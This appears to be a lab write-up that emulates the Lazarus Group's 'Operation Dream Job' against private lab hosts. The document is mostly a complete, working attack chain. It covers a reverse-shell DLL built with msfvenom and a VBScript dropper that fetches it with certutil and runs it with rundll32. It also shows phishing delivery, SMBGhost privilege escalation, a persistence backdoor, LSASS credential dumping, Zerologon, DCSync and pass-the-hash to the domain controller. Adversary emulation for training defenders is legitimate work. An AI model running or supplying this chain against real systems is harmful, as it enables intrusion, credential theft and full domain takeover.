# Adversary Emulation: Operation Dream Job (Lazarus APT)

This document details the step-by-step offensive execution replicating the Lazarus Group's TTPs. The emulation encompasses four primary phases, navigating from an external perimeter breach to total Active Directory (AD) domain compromise.

---

## Environment Target Scoping
* **Attacker IP (Kali Linux):** `192.168.1.15`
* **Victim Endpoint (Windows 10):** `192.168.10.100`
* **Domain Controller (Windows Server):** `192.168.10.10`
* **DMZ Web & Mail Server:** `192.168.20.10`
* **Malware Staging URL (DVWA):** `http://192.168.20.10:4280/hackable/uploads/payload.dll`

---

##  Pre-Exploitation Configuration (DC Setup)
To ensure the target environment strictly aligns with the required testing parameters, specific services and firewall rules are pre-configured on the Domain Controller.

DC machine
```powershell
Start-Service Netlogon
New-NetFirewallRule -DisplayName "Allow Admin RPC Maintenance" -Direction Inbound -Action Allow -RemoteAddress 192.168.10.100 -Protocol TCP -LocalPort RPC, 49152-65535
```
![Powershell result](2026-07-02-01-23-10.png)


##  Phase 1: Initial Access & Payload Staging
**1. Payload Generation**
First, a malicious dynamic-link library (DLL) payload is generated using `msfvenom`. This payload is configured to initiate a reverse TCP connection back to the external attacker infrastructure.
```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.15 LPORT=4444 -f dll > payload.dll
```

Second, a malicious `DreamJobOffer.vbs` (VBScript) file is created to utilize the WScript.Shell object. This script acts as the initial foothold, designed to download the payload via certutil.exe and execute it via `rundll32.exe`.

```bash
Set objShell = CreateObject("WScript.Shell")
downloadCommand = "cmd.exe /c certutil.exe -urlcache -split -f http://192.168.20.10:4280/hackable/uploads/payload.dll C:\ProgramData\winapi.dll"
objShell.Run downloadCommand, 0, True 
executeCommand = "cmd.exe /c rundll32.exe C:\ProgramData\winapi.dll, main"
objShell.Run executeCommand, 0, False
```


**2. Payload Delivery via Spearphishing**
The attack initiates with a spearphishing email directed at the corporate employee (`nhanvien@soclab.local`). The payload is delivered directly through the mail server utilizing swaks (Swiss Army Knife for SMTP).

.vbs file 
```bash
swaks --to nhanvien@soclab.local \
--from hr@soclab.local --server 192.168.20.10 --port 587 --auth LOGIN \
--auth-user "hr@soclab.local" --auth-password "password123" \
--header "Subject: Internal Move - New Career Opportunity" \ 
--body email_body.txt \
--attach DreamJobOffer.zip\

```

**3. Establishing the External Listener**
Prior to payload execution, a Metasploit handler is configured on the external attacker machine. Upon the victim executing the .vbs file, the first Meterpreter shell is successfully established.

```bash
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST [IP]
msf6 exploit(multi/handler) > set LPORT 4444
msf6 exploit(multi/handler) > run
```

![Spearphishing Email](2026-07-02-01-06-12.png)

**2. Establishing the External Listener**
Prior to payload execution, a Metasploit handler is configured on the external attacker infrastructure to intercept the incoming reverse shell connection.

```bash
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST 192.168.1.15
msf6 exploit(multi/handler) > set LPORT 4444
msf6 exploit(multi/handler) > run
```

##  Phase 2: Privilege Escalation & Persistence
**1. Context Assessment & UAC Check**
After the victimrun the `.vbs` file, we gain the first meterpreter shell. Operating within the newly acquired shell, we evaluate the current privileges utilizing the `local_exploit_suggester`.

```bash
use post/multi/recon/local_exploit_suggester
set session 1
run
```

![LPE Scanning](image.png)

Seeing that UAC can be potentially bypassed
We drop into a system shell to manually verify the group context.

```shell
whoami /groups	
```

![UAC bypassed checking](2026-07-02-01-27-50.png)

See that there is no BUILTIN\Administrators anywhere in the list, you are a Standard User. Since a standard UAC bypass will fail with an access-denied error, we proceed with a kernel-level exploit.


**Exploiting SMBGhost (CVE-2020-0796)**
To elevate privileges, the SMBGhost local privilege escalation (LPE) module is deployed.

```bash
use exploit/windows/local/cve_2020_0796_smbghost
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set target 0
set session 1
run
```

![LPE exploit](2026-07-02-01-29-46.png)

This successfully yields a secondary Meterpreter session with full NT `AUTHORITY\SYSTEM` authority.

![Authority check](2026-07-02-01-30-35.png)

**Establishing Persistence**
With absolute local control, a persistent backdoor is installed using the persistence_service module (yielding a 3rd session) to ensure access survives system reboots.

```bash
use exploit/windows/local/persistence_service
set session 2
set payload payload/windows/meterpreter/reverse_tcp  
set target 0
set LHOST 192.168.1.15
set LPORT 7777
run
```

##  Phase 3: Credential Access & Internal Discovery
**Credential Harvesting**
Within the elevated Meterpreter shell, the kiwi extension is loaded to interact directly with the LSASS memory space and extract credentials.

```bash
load kiwi
kiwi_cmd sekurlsa::logonpasswords
```

**Active Directory Reconnaissance**
Native Windows binaries are utilized to silently map the network, identify the domain name, and locate the Domain Controller.

```shell
wmic computersystem get domain
```

![targetdomain](2026-07-02-01-33-46.png)

Try to find the DC in the domain
```bash
nltest /dclist:nal.local
```

![locatingdc](2026-07-02-01-34-28.png)

Then ping the domain name to resolve the specific Domain Controller

![resolveip](2026-07-02-01-34-51.png)

Get the ip of 192.168.10.10


**Establishing SOCKS4a Proxy & Routing**
To prepare for lateral movement, the compromised endpoint is weaponized as an internal routing node using Metasploit's autoroute and a SOCKS4a proxy on port 1080.

```bash
use multi/manage/autoroute
set SESSION 1
run
```

![](2026-07-02-01-35-41.png)

```bash
use auxiliary/server/socks_proxy	
set SRVHOST 127.0.0.1
set SRVPORT 1080
set VERSION 4a
run -j
```

![](2026-07-02-01-36-03.png)

##  Phase 4: Lateral Movement & Domain Compromise
To orchestrate the final domain takeover, two synchronized terminals are utilized through the established SOCKS proxy.

**Zerologon Exploitation (Terminal 1)**
The Zerologon (CVE-2020-1472) vulnerability is exploited to forcefully reset the DC01$ machine account password to an empty string

```bash
use auxiliary/admin/dcerpc/cve_2020_1472_zerologon
set NBNAME DC01
set RHOSTS 192.168.10.10
run
```
**Extracting the NTDS.dit Database via DCSync (Terminal 2)**
Immediately following a successful password reset, impacket-secretsdump is routed through Proxychains to execute a DCSync attack, authenticating with the forged empty hash.

```bash
proxychains impacket-secretsdump -hashes :31d6cfe0d16ae931b73c59d7e0c089c0 -just-dc 'DC01$@192.168.10.10'
```

![domainntlmhash](2026-07-02-01-38-22.png)

**Pass-the-Hash & Total Takeover**
Utilizing the extracted Domain Admin hash, impacket-psexec is executed to gain an unauthenticated, remote administrative shell over SMB.

```bash
proxychains impacket-psexec -hashes aad3b435b51404eeaad3b435b51404ee:58cc4bbcd5435baf26167ee3d33336a4 Administrator@192.168.10.10
```

This Pass-the-Hash (PtH) technique successfully grants a SYSTEM authority shell on the primary Domain Controller, allowing for the execution of any arbitrary malware and completing the total compromise of the enterprise infrastructure.
